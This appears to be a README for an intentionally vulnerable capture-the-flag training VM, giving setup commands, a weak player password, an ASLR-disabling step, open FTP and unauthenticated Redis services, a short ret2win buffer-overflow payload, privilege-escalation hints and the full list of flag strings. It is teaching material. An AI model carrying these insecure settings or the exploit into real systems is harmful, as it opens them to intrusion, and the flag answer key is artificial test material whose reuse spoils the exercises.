README Instructions

1. Quick facts / credentials
	VM OS: Ubuntu 25.04 (amd64)
	Player account:
	Username: angelo
	Password: angelo
	CTF root: /opt/ctf
	Important challenge folders:
	Web: /opt/ctf/web
	Binaries: /opt/ctf/bins
	Crypto: /opt/ctf/crypto
	Forensics: /opt/ctf/forensics
	Network: /opt/ctf/network
	Flags (seed/copy): /opt/ctf/flags
	Docs: /opt/ctf/docs


2. Network / service ports

Services are hosted on the VM. Replace 192.168.159.140 with hostname -I output.

Service	Port	Purpose	Test command
Web (Flask via Gunicorn)	8080/tcp	XSS & SQLi	curl http://127.0.0.1:8080/
FTP (vsftpd)	21/tcp	Anonymous FTP challenge	curl -s --user anonymous:any ftp://127.0.0.1/flag_ftp.txt
Redis	6379/tcp	Open Redis/no-auth	redis-cli -h 127.0.0.1 GET ctf:flag

Verify listening sockets:
ss -tulpen | grep -E ':8080|:21|:6379' || true


3. Setup steps 

Run as root for the system steps. 

1.	Update OS:
sudo apt update && sudo apt -y full-upgrade

2.	Create CTF folder structure and player:

sudo mkdir -p /opt/ctf/{web,bins,crypto,forensics,network,docs,flags}
sudo chown -R root:root /opt/ctf
sudo chmod -R 755 /opt/ctf

# create player (if not present)
sudo adduser --disabled-password --gecos "" angelo
echo "angelo:angelo" | sudo chpasswd

3.	Install tooling:

sudo apt -y install build-essential gcc-multilib gdb python3 python3-venv python3-pip git curl wget vsftpd redis-server

4.	(Optional for binaries training) make lab deterministic:

echo 'kernel.randomize_va_space = 0' | sudo tee /etc/sysctl.d/99-ctf-aslr.conf
sudo sysctl --system
Note: This disables ASLR system-wide (lab only). Re-enable for production.
5.	Prepare web venv (example):
sudo -u angelo bash -lc 'mkdir -p /opt/ctf/web && python3 -m venv /opt/ctf/web/venv'
/opt/ctf/web/venv/bin/pip install --upgrade pip
/opt/ctf/web/venv/bin/pip install flask gunicorn

5.	Place code/artifacts in the respective folders. Set ownership/permissions as intended in the build log.

6.	Start/reload services:
sudo systemctl daemon-reload
sudo systemctl enable --now ctf-web         
sudo systemctl restart vsftpd
sudo systemctl restart redis-server

4.	Quick test commands — verify challenge availability

Run these as the player (angelo) where appropriate.

4.1 Web
Check web is up,
curl -s http://127.0.0.1:8080/ | head

Greet endpoint (reflection test)
curl -s "http://127.0.0.1:8080/greet?name=test" | sed -n '1,3p'

Login page (manual or curl)
curl -s http://127.0.0.1:8080/login

verification: open http://192.168.159.140:8080 in your host browser pointed to VM.

4.2 Binaries

file /opt/ctf/bins/*
readelf -h /opt/ctf/bins/bof_ret2win | grep 'Type\|Class'
nm -n /opt/ctf/bins/bof_ret2win | grep -E '\bwin$'

•	Example exploit test for ret2win (as player):

run interactive exploit from player account,
python3 - <<'PY' | /opt/ctf/bins/bof_ret2win
import struct,sys
offset = 88
win = 0x4011b6
sys.stdout.buffer.write(b"A"*offset + struct.pack("<Q", win) + b"\n")
PY


4.3 Crypto

Repeating-key XOR

grep '^cipher_hex=' /opt/ctf/crypto/xor_cipher.txt

Use solver scripts in /opt/ctf/docs or the tiny solver in the walkthrough

RSA shared-prime

head -n 1 /opt/ctf/crypto/rsa1.json
head -n 1 /opt/ctf/crypto/rsa2.json

Use gcd-based solver from /opt/ctf/docs/solve_rsa_sharedprime.py

4.4 Forensics

•	PCAP: Open /opt/ctf/forensics/http_basic.pcap in Wireshark; filter http and inspect Authorization header.
•	PNG LSB: Open /opt/ctf/forensics/stego.png in StegSolve or similar.

4.5 Network

FTP anonymous

curl -s --user anonymous:any ftp://127.0.0.1/flag_ftp.txt

Redis
redis-cli -h 127.0.0.1 GET ctf:flag

4.6 Privilege escalation

Show sudoers entries for angelo
sudo -l -U angelo

Check cron/script for world-writable
ls -l /usr/local/bin/backup.sh /etc/cron.d/ctf_backup

5.	Where flags are (for graders / verification)

The flags are intentionally placed at the end of each exploit path.

 Below is a quick map of locations and expected flag strings:
•	Web (XSS): FLAG{web_reflected_xss_medium} (DB, hinted via cookie)
•	Web (SQLi): FLAG{web_sqli_admin_hard} (DB, returned to admin)
•	Binaries (ret2win): FLAG{bin_bof_ret2win_medium} (printed by win())
•	Binaries (fmt overwrite): FLAG{bin_fmt_got_overwrite_hard} (printed by flag() after GOT overwrite)
•	Crypto (XOR): FLAG{crypto_repeating_xor_medium} (plaintext of xor cipher)
•	Crypto (RSA): FLAG{crypto_rsa_shared_prime_hard} (decrypted from rsa1.json/rsa2.json)
•	Forensics (PCAP): FLAG{forensics_http_basic_medium} (in Authorization credentials)
•	Forensics (PNG LSB): FLAG{forensics_png_lsb_hard} (stego content)
•	Network (FTP): FLAG{network_ftp_anonymous_medium} (/srv/ftp/flag_ftp.txt)
•	Network (Redis): FLAG{network_redis_noauth_hard} (value of ctf:flag)
•	Priv-Esc (sudo): FLAG{privesc_sudo_nopasswd_medium} (/root/flag_sudo.txt)
•	Priv-Esc (cron): FLAG{privesc_cron_world_writable_hard} (/root/flag_cron.txt, or copied to /tmp after cron backdoor)

6.	Notes for testing & grading

•	Reproducibility: follow the order: systemctl status → 
confirm ports with ss 
run category-specific tests listed above. 
                                            Screenshots capturing the command output are sufficient evidence.

•	Safe grading: Grading inside the VM or an isolated lab network. The VM is intentionally vulnerable.

•	Time to solve expectation: a student familiar with basic web/binary/crypto/forensics techniques should be able to solve each medium challenge in 10–30 minutes; hard challenges may take longer. 
